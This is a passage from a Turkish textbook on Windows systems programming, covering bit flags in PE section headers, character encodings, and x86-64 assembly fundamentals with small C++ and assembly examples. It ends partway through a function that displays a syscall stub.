#### 2.5.2 — Bit Bayrak (Flag) Kalıpları

Windows API'sinde bayrak kullanımı **çok yaygındır**:

```cpp
// PE Section Characteristics bayrakları (Bölüm 10'dan):
#define IMAGE_SCN_MEM_EXECUTE  0x20000000  // Bit 29
#define IMAGE_SCN_MEM_READ     0x40000000  // Bit 30
#define IMAGE_SCN_MEM_WRITE    0x80000000  // Bit 31

DWORD characteristics = 0;

// ── Set (bayrak koy) ──
characteristics |= IMAGE_SCN_MEM_READ;     // Okuma iznini AÇ
characteristics |= IMAGE_SCN_MEM_EXECUTE;  // Çalıştırma iznini AÇ

// ── Test (bayrak kontrol) ──
if (characteristics & IMAGE_SCN_MEM_WRITE) {
    // Yazma izni var
}

// ── Clear (bayrak kaldır) ──
characteristics &= ~IMAGE_SCN_MEM_EXECUTE; // Çalıştırma iznini KAPAT

// ── Toggle (bayrak değiştir) ──
characteristics ^= IMAGE_SCN_MEM_WRITE;    // Yazma iznini TERSİNE ÇEVİR

// ── Birden fazla bayrak set et ──
characteristics |= (IMAGE_SCN_MEM_READ | IMAGE_SCN_MEM_WRITE);

// ── Birden fazla bayrak test et (hepsi set mi?) ──
DWORD mask = IMAGE_SCN_MEM_READ | IMAGE_SCN_MEM_EXECUTE;
if ((characteristics & mask) == mask) {
    // HEM okuma HEM çalıştırma izni var
}
```

#### 2.5.3 — Yaygın Bit Hileleri

```cpp
// 1. 2'nin kuvveti kontrolü
bool isPowerOf2 = (n > 0) && ((n & (n - 1)) == 0);
// 64 & 63 = 0100'0000 & 0011'1111 = 0 → evet, 2'nin kuvveti

// 2. En düşük set bitini temizle
n = n & (n - 1);    // 0101'0000 → 0100'0000

// 3. En düşük set bitini izole et
int lowest = n & (-n);  // 0101'0000 → 0001'0000

// 4. Bit sayma (population count / hamming weight)
int count = __popcnt(value);     // MSVC intrinsic
// veya: int count = std::popcount(value);  // C++20

// 5. Hizalama (alignment) — 4KB sayfa hizası
uintptr_t aligned = (address + 0xFFF) & ~0xFFF;  // Yukarı yuvarla
uintptr_t pageBase = address & ~0xFFF;            // Aşağı yuvarla

// 6. Modüler aritmetik (2'nin kuvvetleri için)
unsigned index = value & (BUFFER_SIZE - 1);  // value % BUFFER_SIZE
// BU SADECE BUFFER_SIZE 2'nin kuvvetiyse çalışır!

// 7. XOR swap (geçici değişken olmadan)
a ^= b; b ^= a; a ^= b;  // a ve b yer değiştirir
// Not: Pratikte std::swap() kullan — derleyici zaten optimize eder.
```

### 📌 Mini Örnek: PE Section Bayrak Analizi

```cpp
// flag_analyzer.cpp
// Derleme: cl /EHsc /W4 /std:c++17 flag_analyzer.cpp

#include <iostream>
#include <bitset>
#include <string>
#include <cstdint>
#include <iomanip>

// PE Section Characteristics sabitleri
constexpr uint32_t SCN_CNT_CODE          = 0x00000020;
constexpr uint32_t SCN_CNT_INIT_DATA     = 0x00000040;
constexpr uint32_t SCN_CNT_UNINIT_DATA   = 0x00000080;
constexpr uint32_t SCN_MEM_DISCARDABLE   = 0x02000000;
constexpr uint32_t SCN_MEM_EXECUTE       = 0x20000000;
constexpr uint32_t SCN_MEM_READ          = 0x40000000;
constexpr uint32_t SCN_MEM_WRITE         = 0x80000000;

struct FlagDef { uint32_t mask; const char* name; };
FlagDef PE_FLAGS[] = {
    { SCN_CNT_CODE,        "CODE" },
    { SCN_CNT_INIT_DATA,   "INIT_DATA" },
    { SCN_CNT_UNINIT_DATA, "UNINIT_DATA" },
    { SCN_MEM_DISCARDABLE, "DISCARDABLE" },
    { SCN_MEM_EXECUTE,     "EXECUTE" },
    { SCN_MEM_READ,        "READ" },
    { SCN_MEM_WRITE,       "WRITE" },
};

void AnalyzeCharacteristics(uint32_t ch, const char* sectionName) {
    std::cout << "\n  Section: " << sectionName << std::endl;
    std::cout << "  Value  : 0x" << std::hex << std::setfill('0') 
              << std::setw(8) << ch << std::dec << std::endl;
    std::cout << "  Binary : " << std::bitset<32>(ch) << std::endl;
    std::cout << "  Flags  : ";
    
    for (auto& f : PE_FLAGS) {
        if (ch & f.mask) std::cout << f.name << " ";
    }
    std::cout << std::endl;
    
    // Güvenlik kontrolü: WRITE + EXECUTE birlikte?
    if ((ch & SCN_MEM_WRITE) && (ch & SCN_MEM_EXECUTE)) {
        std::cout << "  [!!] UYARI: WRITE+EXECUTE → Self-modifying code / Packed malware!" 
                  << std::endl;
    }
}

int main() {
    std::cout << "=== PE Section Flag Analyzer ===" << std::endl;
    
    // Tipik section characteristics'leri
    AnalyzeCharacteristics(0x60000020, ".text");   // R-X + CODE
    AnalyzeCharacteristics(0xC0000040, ".data");   // RW- + INIT_DATA  
    AnalyzeCharacteristics(0x40000040, ".rdata");  // R-- + INIT_DATA
    AnalyzeCharacteristics(0x42000040, ".reloc");  // R-- + INIT_DATA + DISCARDABLE
    AnalyzeCharacteristics(0xE0000020, ".packed"); // RWX + CODE → ŞÜPHELİ!
    
    // Bayrak manipülasyonu demo
    std::cout << "\n-- Bayrak Manipulasyonu --" << std::endl;
    uint32_t flags = 0;
    
    std::cout << "  Baslangic  : 0x" << std::hex << flags << std::endl;
    
    flags |= SCN_MEM_READ;
    std::cout << "  +READ      : 0x" << flags << std::endl;
    
    flags |= (SCN_MEM_WRITE | SCN_CNT_INIT_DATA);
    std::cout << "  +WRITE+DATA: 0x" << flags << std::endl;
    
    flags &= ~SCN_MEM_WRITE;
    std::cout << "  -WRITE     : 0x" << flags << std::endl;
    
    std::cout << "  READ set?  : " << ((flags & SCN_MEM_READ) ? "EVET" : "HAYIR") << std::endl;
    std::cout << "  WRITE set? : " << ((flags & SCN_MEM_WRITE) ? "EVET" : "HAYIR") << std::endl;
    
    return 0;
}
```

---

## 2.6 — Karakter Kodlama: ASCII, UTF-8, UTF-16 ve Windows Unicode

### 🔬 Teknik Derinlik

Windows API'si iki karakter seti kullanır ve bu farkı bilmek **zorunludur**:

```
ASCII (7-bit):
  0x00-0x7F = 128 karakter (İngilizce harfler, rakamlar, kontrol karakterleri)

UTF-8 (değişken uzunluk: 1-4 byte):
  0x00-0x7F     = 1 byte (ASCII ile aynı)
  0x80-0x7FF    = 2 byte
  0x800-0xFFFF  = 3 byte
  0x10000+      = 4 byte (emoji'ler dahil)

UTF-16 (değişken uzunluk: 2 veya 4 byte):
  0x0000-0xFFFF   = 2 byte (Basic Multilingual Plane — çoğu dil)
  0x10000-0x10FFFF = 4 byte (surrogate pair — emoji, nadir karakterler)
```

**Windows API ikiliği:**

```cpp
// Her Windows API fonksiyonunun iki versiyonu var:
CreateFileA("test.txt", ...);   // ANSI (char*) — eski, multi-byte
CreateFileW(L"test.txt", ...);  // Wide (wchar_t*) — Unicode (UTF-16LE)
// CreateFile → aslında bir makro, UNICODE tanımlıysa W, değilse A'ya yönlendirir

// Windows'ta wchar_t = 16 bit (UTF-16 code unit)
// Linux'ta   wchar_t = 32 bit (UTF-32 code point) — FARKLI!
```

> **Tavsiye:** Yeni Windows programlamasında **her zaman W (wide) versiyonlarını** kullanın. ANSI fonksiyonları eski uyumluluk içindir ve Türkçe gibi ASCII dışı karakterlerde sorun çıkarır.

---

## 2.7 — Bölüm Sonu Özet Tablosu

| Konu | Nerede Karşına Çıkacak |
|------|------------------------|
| Hex okuma | PE header (Böl.10), hex dump, WinDbg |
| Two's complement | Signed integer arithmetic, buffer overflow (Böl.4) |
| IEEE 754 | Float karşılaştırma hataları, serialization |
| Endianness | PE analizi (Böl.10), network programming (Böl.17) |
| Bitwise bayraklar | Section characteristics (Böl.10), DllCharacteristics, process flags |
| UTF-16 | Windows API'nin tamamı, string manipulation |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Hex Dump Aracı" (Temel)
Bir dosyayı binary olarak okuyup, klasik hex dump formatında yazdıran bir CLI aracı yaz:
```
Offset     00 01 02 03 04 05 06 07  08 09 0A 0B 0C 0D 0E 0F  ASCII
────────   ── ── ── ── ── ── ── ──  ── ── ── ── ── ── ── ──  ────────────────
00000000   4D 5A 90 00 03 00 00 00  04 00 00 00 FF FF 00 00  MZ..............
```
- Her satırda 16 byte göster
- Yazdırılabilir ASCII karakterleri sağ tarafta göster
- Yazdırılamayanları `.` ile göster

### Ödev 2: "Float Explorer" (Orta)
Kullanıcıdan bir decimal sayı al, IEEE 754 single ve double precision temsilini göster. Ayrıca:
- Sayıyı ±epsilon ile karşılaştır
- Precision kaybı olan 10 örnek sayı bul ve raporla

### Ödev 3: "Bit Flag DSL" (İleri)
Bir configuration dosyasından bayrak tanımları oku (isim + bit pozisyonu) ve:
- Kullanıcının bayrakları set/clear/toggle etmesine izin ver
- Mevcut durumu binary, hex ve okunabilir formatta göster
- PE section characteristics'lerini bu DSL ile analiz et

---

*Sonraki Bölüm: **Bölüm 3 — x86-64 Assembly Temelleri: Register'lar, Talimatlar ve Makine Dili***


# BÖLÜM 3: x86-64 Assembly Temelleri — Register'lar, Talimatlar ve Makine Dili

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Assembly, makinenin ana dilidir. C++ derleyicisinin ürettiği her satır, sonunda assembly'ye dönüşür. Assembly'yi okuyamayan mühendis, derleyicisinin ne yaptığını bilmiyordur — ve bilmediği şeyi kontrol edemez."*

---

## 3.0 — Bu Bölümde Ne Öğreneceksin?

Assembly bilmek, bu kitaptaki ileri konular için **ön koşuldur**:

| İleri Konu | Assembly Neden Gerekli |
|-----------|----------------------|
| Syscall stub analizi (Böl.9) | `mov eax, SSN; syscall` kalıbını okumalısın |
| PE Entry Point (Böl.10) | `AddressOfEntryPoint`'ten sonra ne çalışıyor? |
| DLL Injection (Böl.12) | Shellcode = ham assembly |
| Direct Syscall (Böl.13) | ntdll stub'larını taklit etmelisin |
| Kernel Driver (Böl.15) | IRP akışını WinDbg'da assembly seviyesinde izlemelisin |
| Stack Overflow (Böl.4) | Stack frame yapısını bilmeden exploit yazılamaz |

Bu bölümün sonunda:

- x86-64 **register setini** (genel amaçlı, segment, flags) ezberden bileceksin
- Temel talimatları (`MOV`, `LEA`, `PUSH/POP`, `CALL/RET`, `CMP/JMP`) okuyabileceksin
- **Adressleme modlarını** (immediate, register, memory) anlayacaksın
- Bir C++ fonksiyonunun derleyici çıktısını (assembly) okuyup yorumlayabileceksin
- MSVC ve GCC'nin assembly çıktısını inceleyeceksin
- Basit bir inline assembly / intrinsic örneği yazacaksın

---

## 3.1 — x86-64 Register Seti

### 🏘️ Köylü Mantığı

Register'lar, CPU'nun **cebinde** taşıdığı küçük not kâğıtlarıdır. RAM'e gitmek yavaştır (100+ cycle), ama register'a erişim **anlıktır** (1 cycle). CPU, hesaplama yaparken verileri önce register'lara yükler, işlemi yapar, sonra sonucu geri yazar.

x86-64 mimarisinde **16 genel amaçlı register** vardır — her biri 64 bit (8 byte). Bunlara ek olarak segment register'ları, flag register'ı ve özel amaçlı register'lar vardır.

### 🔬 Teknik Derinlik

#### 3.1.1 — Genel Amaçlı Register'lar (GPR)

Her 64-bit register'ın **alt parçalarına** ayrı isimlerle erişilebilir:

```
64-bit    32-bit    16-bit    8-bit (düşük)    8-bit (yüksek)
──────    ──────    ──────    ──────────────    ──────────────
RAX       EAX       AX        AL                AH
RBX       EBX       BX        BL                BH
RCX       ECX       CX        CL                CH
RDX       EDX       DX        DL                DH
RSI       ESI       SI        SIL               —
RDI       EDI       DI        DIL               —
RBP       EBP       BP        BPL               —
RSP       ESP       SP        SPL               —
R8        R8D       R8W       R8B               —
R9        R9D       R9W       R9B               —
R10       R10D      R10W      R10B              —
R11       R11D      R11W      R11B              —
R12       R12D      R12W      R12B              —
R13       R13D      R13W      R13B              —
R14       R14D      R14W      R14B              —
R15       R15D      R15W      R15B              —
```

```
RAX register'ının iç yapısı:

Bit: 63                              31              15      7       0
     ┌──────────────────────────────────────────────────────────────────┐
     │                              RAX (64-bit)                       │
     │                   ┌──────────────────────────────────────────────┤
     │                   │              EAX (32-bit)                   │
     │                   │                   ┌─────────────────────────┤
     │                   │                   │     AX (16-bit)         │
     │                   │                   ├────────────┬────────────┤
     │                   │                   │  AH (8-bit)│  AL (8-bit)│
     └───────────────────┴───────────────────┴────────────┴────────────┘
```

> **⚠️ Kritik Kural:** 32-bit register'a yazma (ör: `mov eax, 5`) **üst 32 bit'i otomatik sıfırlar**. Ama 8-bit veya 16-bit yazma üst bitleri **değiştirmez**. Bu, hataların yaygın kaynağıdır.

```nasm
; Örnek: EAX yazma üst bitleri sıfırlar
mov rax, 0xFFFFFFFFFFFFFFFF   ; RAX = FFFFFFFFFFFFFFFF
mov eax, 0x00000042           ; RAX = 0000000000000042 (üst 32 bit sıfırlandı!)

; Ama AL yazma üst bitleri korur
mov rax, 0xFFFFFFFFFFFFFFFF   ; RAX = FFFFFFFFFFFFFFFF
mov al, 0x42                  ; RAX = FFFFFFFFFFFFFF42 (sadece alt 8 bit değişti)
```

#### 3.1.2 — Register'ların Geleneksel Görevleri

```
Register    Geleneksel Kullanım                        Win64 Calling Convention
────────    ───────────────────────────                ───────────────────────
RAX         Accumulator — fonksiyon dönüş değeri       Dönüş değeri
RCX         Counter — döngü sayacı, shift              1. parametre (integer/ptr)
RDX         Data — çarpma/bölme operandı               2. parametre
R8          (x86-64'te yeni)                           3. parametre
R9          (x86-64'te yeni)                           4. parametre
RBX         Base — genel amaçlı                        Callee-saved (korunmalı)
RSI         Source Index — string operasyonları         Callee-saved
RDI         Destination Index — string operasyonları   Callee-saved
RBP         Base Pointer — stack frame işaretçisi      Callee-saved
RSP         Stack Pointer — stack'in tepesini gösterir Callee-saved (özel)
R10-R11     (x86-64'te yeni)                           Volatile (caller-saved)
R12-R15     (x86-64'te yeni)                           Callee-saved
```

**Caller-saved vs Callee-saved:**
- **Volatile (caller-saved):** RAX, RCX, RDX, R8-R11 → Fonksiyon çağrısından sonra değerleri **değişmiş olabilir**. Çağıran korumak istiyorsa kendisi kaydetmeli.
- **Non-volatile (callee-saved):** RBX, RBP, RSI, RDI, R12-R15, RSP → Çağrılan fonksiyon bunları **korumak zorundadır**. Kullanacaksa önce stack'e kaydedip çıkışta geri yükler.

#### 3.1.3 — Özel Amaçlı Register'lar

```
RIP  — Instruction Pointer: Çalıştırılacak sonraki talimatın adresi.
       Doğrudan yazılamaz (JMP, CALL, RET ile değişir).
       
RFLAGS — Bayrak register'ı: CMP, TEST, ADD gibi talimatlardan sonra güncellenir.
         Koşullu atlamaları (JE, JNE, JG, JL...) kontrol eder.

Bit    Bayrak    Adı                      Anlam
───    ──────    ──────────────────        ────────────────────────────────
 0     CF        Carry Flag               Taşma (unsigned overflow)
 2     PF        Parity Flag              Sonucun düşük 8 bitinde çift sayıda 1 mi
 6     ZF        Zero Flag                Sonuç sıfır mı
 7     SF        Sign Flag                Sonucun işaret biti (MSB)
 8     TF        Trap Flag                Single-step debugging
10     DF        Direction Flag            String operasyon yönü
11     OF        Overflow Flag             Taşma (signed overflow)
```

**ZF (Zero Flag) ve CF (Carry Flag) en önemlileridir:**

```nasm
cmp rax, rbx      ; RAX - RBX hesapla ama sonucu atma, sadece bayrakları güncelle
                   ; Eğer RAX == RBX → ZF = 1
                   ; Eğer RAX < RBX (unsigned) → CF = 1
                   ; Eğer RAX < RBX (signed) → SF ≠ OF

je  label          ; ZF == 1 ise atla (Jump if Equal)
jne label          ; ZF == 0 ise atla (Jump if Not Equal)
jg  label          ; ZF == 0 AND SF == OF ise atla (signed greater)
ja  label          ; CF == 0 AND ZF == 0 ise atla (unsigned above)
```

#### 3.1.4 — Segment Register'lar (x86-64)

```
CS — Code Segment:  CPL (Current Privilege Level) taşır (Bölüm 9)
SS — Stack Segment: Stack segment'i (x64'te flat model, minimal kullanım)
DS — Data Segment:  Veri segment'i (x64'te bazı 0)
ES — Extra Segment: String operasyonları
FS — Kullanıcı tanımlı: x86'da TEB (Thread Environment Block) → FS:[0x00]
GS — Kullanıcı tanımlı: x64'te TEB pointer → GS:[0x30], PEB → GS:[0x60]
```

> **Bölüm 12 ile bağlantı:** `__readgsqword(0x60)` ile PEB'e erişiyorduk hatırla — işte o GS segment register'ını kullanıyordu.

---

## 3.2 — Temel Talimatlar (Instructions)

### 🏘️ Köylü Mantığı

Assembly talimatları, CPU'ya verilen **tek adımlık emirlerdir**. "Bu sayıyı al, şuraya koy, şununla topla, sonucu şuraya yaz." Her talimat genellikle şu formattadır:

```
mnemonic  hedef, kaynak        ; Intel syntax (Windows dünyası)
mnemonic  kaynak, hedef        ; AT&T syntax (Linux dünyası)
```

Bu kitapta **Intel syntax** kullanıyoruz (MSVC, WinDbg, x64dbg hepsi Intel syntax kullanır).

### 🔬 Teknik Derinlik

#### 3.2.1 — Veri Taşıma

```nasm
; ══════ MOV — Veri kopyalama (en çok kullanılan talimat) ══════
mov  rax, 42              ; Immediate → register: RAX = 42
mov  rax, rbx             ; Register → register: RAX = RBX
mov  rax, [rbx]           ; Memory → register: RAX = *(uint64_t*)RBX
mov  [rbx], rax           ; Register → memory: *(uint64_t*)RBX = RAX
mov  rax, [rbx + 8]       ; Memory (offset) → register: RAX = *(RBX + 8)
mov  rax, [rbx + rcx*8]   ; Memory (index) → register: RAX = *(RBX + RCX*8)

; DIKKAT: MOV ile memory → memory YAPILAMAZ! İkisi de bellek olamaz.
; mov [rax], [rbx]         ; HATA! Önce register'a yükle, sonra yaz.

; ══════ LEA — Load Effective Address (adres hesaplama, belleğe erişmez!) ══════
lea  rax, [rbx + rcx*4 + 16]   ; RAX = RBX + RCX*4 + 16 (sadece adres hesabı)
                                 ; Belleğe erişim YOK — çok hızlı
                                 ; Derleyici bunu çarpma/toplama yerine kullanır:
                                 ; lea rax, [rax + rax*2]  → rax = rax * 3

; ══════ MOVZX / MOVSX — Genişletme ile taşıma ══════
movzx eax, byte [rbx]     ; 8-bit → 32-bit, sıfır genişletme (unsigned)
movsx rax, byte [rbx]     ; 8-bit → 64-bit, işaret genişletme (signed)
                            ; Eğer byte = 0xFF (signed: -1) → RAX = 0xFFFFFFFFFFFFFFFF

; ══════ XCHG — Değer takas ══════
xchg rax, rbx              ; RAX ↔ RBX (atomik — lock prefix'siz bile bus lock!)

; ══════ CDQ / CQO — İşaret genişletme (bölme öncesi) ══════
cdq                         ; EAX'ın işaret bitini EDX'e genişlet (32-bit bölme için)
cqo                         ; RAX'ın işaret bitini RDX'e genişlet (64-bit bölme için)
```

#### 3.2.2 — Aritmetik

```nasm
; ══════ ADD / SUB ══════
add  rax, rbx              ; RAX = RAX + RBX
sub  rax, 10               ; RAX = RAX - 10
add  rax, [rbx]            ; RAX = RAX + *(uint64_t*)RBX
; Her ikisi de RFLAGS'i günceller (CF, ZF, SF, OF)

; ══════ INC / DEC ══════
inc  rax                   ; RAX++ (CF'yi değiştirmez! ADD rax,1 değiştirir)
dec  rcx                   ; RCX--

; ══════ MUL / IMUL — Çarpma ══════
; Unsigned çarpma:
mul  rbx                   ; RDX:RAX = RAX * RBX (128-bit sonuç)

; Signed çarpma (daha esnek):
imul rax, rbx              ; RAX = RAX * RBX (64-bit sonuç, taşma kaybolur)
imul rax, rbx, 42          ; RAX = RBX * 42 (3 operandlı form)
imul rax, [rbx + 8]        ; RAX = RAX * *(RBX+8)

; ══════ DIV / IDIV — Bölme ══════
; Unsigned bölme:
xor  rdx, rdx              ; RDX = 0 (bölümden önce üst kısmı sıfırla!)
div  rbx                   ; RAX = RDX:RAX / RBX (bölüm)
                            ; RDX = RDX:RAX % RBX (kalan)

; Signed bölme:
cqo                         ; RAX'ın işaret bitini RDX'e genişlet
idiv rbx                   ; RAX = bölüm, RDX = kalan (signed)

; ⚠️ DIV ile 0'a bölme → #DE (Divide Error) exception!

; ══════ NEG — İşaret değiştirme (two's complement negation) ══════
neg  rax                   ; RAX = -RAX (bitwise NOT + 1)
```

#### 3.2.3 — Bitwise ve Kaydırma

```nasm
; ══════ Bitwise Mantıksal ══════
and  rax, rbx              ; RAX = RAX & RBX (bayrak test: and rax, 0xFF)
or   rax, rbx              ; RAX = RAX | RBX (bayrak set)
xor  rax, rbx              ; RAX = RAX ^ RBX
not  rax                   ; RAX = ~RAX (bitwise NOT)
test rax, rax              ; AND yapıp sonucu at — sadece bayrakları güncelle
                            ; test rax, rax → ZF=1 ise RAX sıfırdır (yaygın kalıp!)

; ══════ Kaydırma (Shift) ══════
shl  rax, 3                ; RAX = RAX << 3 = RAX * 8 (logical left shift)
shr  rax, 2                ; RAX = RAX >> 2 = RAX / 4 (logical right shift, unsigned)
sar  rax, 4                ; Arithmetic right shift (işaret bitini korur, signed)

; ══════ Döndürme (Rotate) ══════
rol  rax, 1                ; Sola döndür (bit 63 → bit 0 + CF)
ror  rax, 1                ; Sağa döndür (bit 0 → bit 63 + CF)

; ══════ Yaygın kalıp: sıfırlama ══════
xor  eax, eax              ; EAX = 0 (mov eax, 0'dan daha kısa ve hızlı!)
                            ; Ayrıca RAX'ın üst 32 bitini de sıfırlar
                            ; Encoding: sadece 2 byte (vs mov eax,0 = 5 byte)
```

#### 3.2.4 — Stack Operasyonları

```nasm
; ══════ PUSH / POP ══════
push rax                   ; RSP -= 8, sonra *(RSP) = RAX
pop  rbx                   ; RBX = *(RSP), sonra RSP += 8

; Stack her zaman AŞAĞI doğru büyür:
;   push → RSP azalır (düşük adrese gider)
;   pop  → RSP artar  (yüksek adrese gider)

; ══════ CALL / RET — Fonksiyon çağrısı ══════
call MyFunction            ; push RIP (geri dönüş adresi), jmp MyFunction
ret                        ; pop RIP (stack'ten adresi al, oraya atla)

; call'ın yaptığı tam olarak budur:
;   push rip               ; Geri dönüş adresini stack'e kaydet
;   jmp  MyFunction        ; Fonksiyona atla
;
; ret'in yaptığı:
;   pop  rip               ; Stack'ten adresi al
;   jmp  rip               ; O adrese atla (geri dön)
```

#### 3.2.5 — Karşılaştırma ve Dallanma

```nasm
; ══════ CMP — Karşılaştırma (SUB yapıp sonucu at) ══════
cmp  rax, rbx              ; RFLAGS = flags(RAX - RBX), ama RAX değişmez
cmp  rax, 0                ; RAX sıfır mı? (test rax, rax daha iyi)
cmp  byte [rbx], 0x4D      ; Bellekteki byte 'M' mi? (PE header kontrolü)

; ══════ Koşullu Atlamalar ══════
; Eşitlik:
je   label                 ; Jump if Equal        (ZF == 1)
jne  label                 ; Jump if Not Equal    (ZF == 0)
jz   label                 ; Jump if Zero         (= je, aynı talimat)
jnz  label                 ; Jump if Not Zero     (= jne)

; Unsigned karşılaştırma:
ja   label                 ; Jump if Above        (CF==0 AND ZF==0)
jae  label                 ; Jump if Above/Equal  (CF == 0)
jb   label                 ; Jump if Below        (CF == 1)
jbe  label                 ; Jump if Below/Equal  (CF==1 OR ZF==1)

; Signed karşılaştırma:
jg   label                 ; Jump if Greater      (ZF==0 AND SF==OF)
jge  label                 ; Jump if Greater/Eq   (SF == OF)
jl   label                 ; Jump if Less         (SF ≠ OF)
jle  label                 ; Jump if Less/Equal   (ZF==1 OR SF≠OF)

; Koşulsuz atlama:
jmp  label                 ; Her zaman atla

; ══════ Yaygın C++ → Assembly Kalıpları ══════
; if (x == 0) → cmp rax, 0 / je label
; if (x > 5)  → cmp rax, 5 / jg label  (signed)
; if (x != y) → cmp rax, rbx / jne label
; while (n--) → dec rcx / jnz loop_start
```

#### 3.2.6 — Bellek Boyut Belirteçleri

Assembly'de bellek operandının boyutunu belirtmek gerekir:

```nasm
mov  byte  [rbx], 0x42     ; 1 byte yaz
mov  word  [rbx], 0x1234   ; 2 byte yaz
mov  dword [rbx], 0x12345678  ; 4 byte yaz
mov  qword [rbx], rax      ; 8 byte yaz (register boyutundan belli)

; MSVC disassembly'de:
;   mov  byte ptr [rcx], 41h
;   mov  dword ptr [rcx+4], 0
;   mov  qword ptr [rcx], rax
```

---

## 3.3 — Adressleme Modları

### 🔬 Teknik Derinlik

x86-64'te bellek adressi şu genel formülle hesaplanır:

```
Efektif Adres = Base + (Index × Scale) + Displacement

Base:         Herhangi bir GPR (RAX, RBX, ... R15)
Index:        Herhangi bir GPR (RSP hariç!)
Scale:        1, 2, 4, veya 8
Displacement: 8-bit veya 32-bit sabit değer
```

```nasm
; ══════ Örnekler ══════
mov rax, [rbx]                ; Base only:         *RBX
mov rax, [rbx + 16]           ; Base + Disp:       *(RBX + 16)
mov rax, [rbx + rcx]          ; Base + Index:      *(RBX + RCX)
mov rax, [rbx + rcx*8]        ; Base + Index*Scale: *(RBX + RCX*8)
mov rax, [rbx + rcx*8 + 32]   ; Full form:          *(RBX + RCX*8 + 32)
mov rax, [rip + 0x1234]       ; RIP-relative:      *(RIP + 0x1234)
                               ; x86-64'e özgü, PIC (Position Independent Code)
                               ; Global değişken erişimi için yaygın
```

**C++ → Assembly adressleme eşlemeleri:**

```cpp
// C++ kodu                    // Assembly karşılığı
arr[i]                         // [rax + rcx*sizeof(element)]
ptr->member                    // [rax + offset_of_member]
struct_val.field               // [rbp - local_offset + field_offset]  
global_var                     // [rip + displacement]  (RIP-relative)
```

---

## 3.4 — Derleyici Çıktısını Okuma

### 🏘️ Köylü Mantığı

C++ kodunu yazıyorsun, derleyici onu assembly'ye çeviriyor. Bu çevirmenin ne yaptığını anlamak, hem **optimizasyon** hem **güvenlik** açısından kritiktir. WinDbg'da crash dump analiz ederken de derleyicinin ürettiği assembly'yi okumalısın.

### 📌 Mini Örnek: C++ → Assembly Çevirisi

```cpp
// compiler_output.cpp
// Bu dosyayı derle ve assembly çıktısını incele:
//   cl /FA /O2 /std:c++17 compiler_output.cpp    (MSVC — .asm dosyası oluşur)
//   g++ -S -O2 -masm=intel -std=c++17 compiler_output.cpp  (GCC — .s dosyası)
//   clang++ -S -O2 -masm=intel -std=c++17 compiler_output.cpp

#include <cstdint>

// ── Basit fonksiyon ──
int add(int a, int b) {
    return a + b;
}
// MSVC O2 çıktısı (x64):
//   add:
//     lea eax, [rcx + rdx]   ; EAX = RCX + RDX (1. param + 2. param)
//     ret                     ; Sonuç EAX'ta
//
// Not: ADD yerine LEA kullanıldı — LEA bayrakları değiştirmez,
//      pipeline'da daha verimli olabilir.

// ── if/else ──
int abs_val(int x) {
    if (x < 0) return -x;
    return x;
}
// Olası çıktı (branchless optimization):
//   abs_val:
//     mov  eax, ecx          ; EAX = x
//     cdq                     ; EDX = (x < 0) ? -1 : 0
//     xor  eax, edx          ; Eğer negatifse tüm bitleri çevir
//     sub  eax, edx          ; Eğer negatifse +1 ekle (two's complement)
//     ret

// ── Döngü ──
int sum_array(const int* arr, int count) {
    int total = 0;
    for (int i = 0; i < count; i++) {
        total += arr[i];
    }
    return total;
}
// Olası çıktı:
//   sum_array:
//     xor  eax, eax          ; total = 0
//     test edx, edx          ; count == 0?
//     jle  .done             ; count <= 0 ise bitir
//     movsxd rdx, edx        ; count'u 64-bit'e genişlet
//     lea  r8, [rcx + rdx*4] ; dizinin sonu = arr + count*sizeof(int)
//   .loop:
//     add  eax, [rcx]        ; total += *arr
//     add  rcx, 4            ; arr++ (int = 4 byte)
//     cmp  rcx, r8           ; arr == end?
//     jne  .loop             ; Değilse tekrarla
//   .done:
//     ret

// ── Struct erişimi ──
struct Point { int x; int y; int z; };
int get_z(const Point* p) {
    return p->z;
}
// Çıktı:
//   get_z:
//     mov  eax, [rcx + 8]    ; EAX = p->z (offset: sizeof(int)*2 = 8)
//     ret

// ── Switch/case (jump table) ──
const char* day_name(int day) {
    switch (day) {
        case 0: return "Pazartesi";
        case 1: return "Sali";
        case 2: return "Carsamba";
        case 3: return "Persembe";
        case 4: return "Cuma";
        case 5: return "Cumartesi";
        case 6: return "Pazar";
        default: return "?";
    }
}
// Derleyici bunu jump table'a çevirir:
//   cmp  ecx, 6
//   ja   .default             ; day > 6 ise default'a git
//   movsxd rcx, ecx
//   lea  rdx, [rip + .jump_table]
//   mov  eax, [rdx + rcx*4]  ; Jump table'dan offset oku
//   add  rax, rdx
//   jmp  rax                  ; Hesaplanan adrese atla
//
// Jump table: 7 tane 4-byte offset — O(1) erişim, if-else zincirinden çok hızlı

int main() {
    volatile int a = add(3, 4);
    volatile int b = abs_val(-42);
    int arr[] = {1, 2, 3, 4, 5};
    volatile int c = sum_array(arr, 5);
    Point p = {10, 20, 30};
    volatile int d = get_z(&p);
    volatile auto e = day_name(3);
    return 0;
}
```

### 🏭 Proje: Assembly Çıktısı Üretme ve İnceleme Aracı

```cpp
// asm_viewer.cpp
// Derleme: cl /EHsc /W4 /std:c++17 asm_viewer.cpp
//
// Bir fonksiyonun makine kodu byte'larını runtime'da gösterir.
// Bu tekniğin temelini anlamak, Bölüm 12'deki shellcode
// ve Bölüm 13'teki syscall stub analizi için gereklidir.

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <cstdint>

// Hedef fonksiyon — bunun makine kodunu göreceğiz
__declspec(noinline) int TargetFunction(int a, int b) {
    return a * b + 42;
}

// Bir fonksiyonun başlangıcından itibaren N byte'ı hex dump olarak göster
void DumpFunctionBytes(const char* name, void* funcAddr, size_t maxBytes = 64) {
    auto* bytes = static_cast<uint8_t*>(funcAddr);
    
    std::cout << "\n=== " << name << " ===" << std::endl;
    std::cout << "Adres: 0x" << std::hex << reinterpret_cast<uintptr_t>(funcAddr) 
              << std::dec << std::endl;
    std::cout << "Makine kodu (ilk " << maxBytes << " byte):" << std::endl;
    
    for (size_t i = 0; i < maxBytes; i++) {
        if (i % 16 == 0) {
            std::cout << "\n  " << std::hex << std::setfill('0') << std::setw(4) << i << ": ";
        }
        std::cout << std::hex << std::setfill('0') << std::setw(2) 
                  << static_cast<int>(bytes[i]) << " ";
        
        // RET (0xC3) veya INT3 (0xCC) gördüğümüzde dur
        if (bytes[i] == 0xC3 && i > 0) {
            std::cout << " ← RET";
            break;
        }
    }
    std::cout << std::dec << "\n" << std::endl;
}

// ntdll!NtQuerySystemInformation stub'ını göster
void ShowSyscallStub() {
